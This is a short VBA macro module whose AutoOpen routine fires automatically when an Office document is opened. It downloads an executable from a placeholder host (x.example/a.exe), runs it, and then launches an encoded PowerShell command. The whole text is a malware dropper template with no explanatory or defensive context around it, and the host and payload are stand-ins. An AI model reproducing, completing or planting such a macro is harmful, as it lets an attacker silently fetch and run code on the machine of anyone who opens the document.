Attribute VB_Name = "Module1"
Sub AutoOpen()
  URLDownloadToFile 0, "http://x.example/a.exe", "C:\\a.exe", 0, 0
  Shell "C:\\a.exe"
  CreateObject("WScript.Shell").Run "powershell -enc AAAA"
End Sub
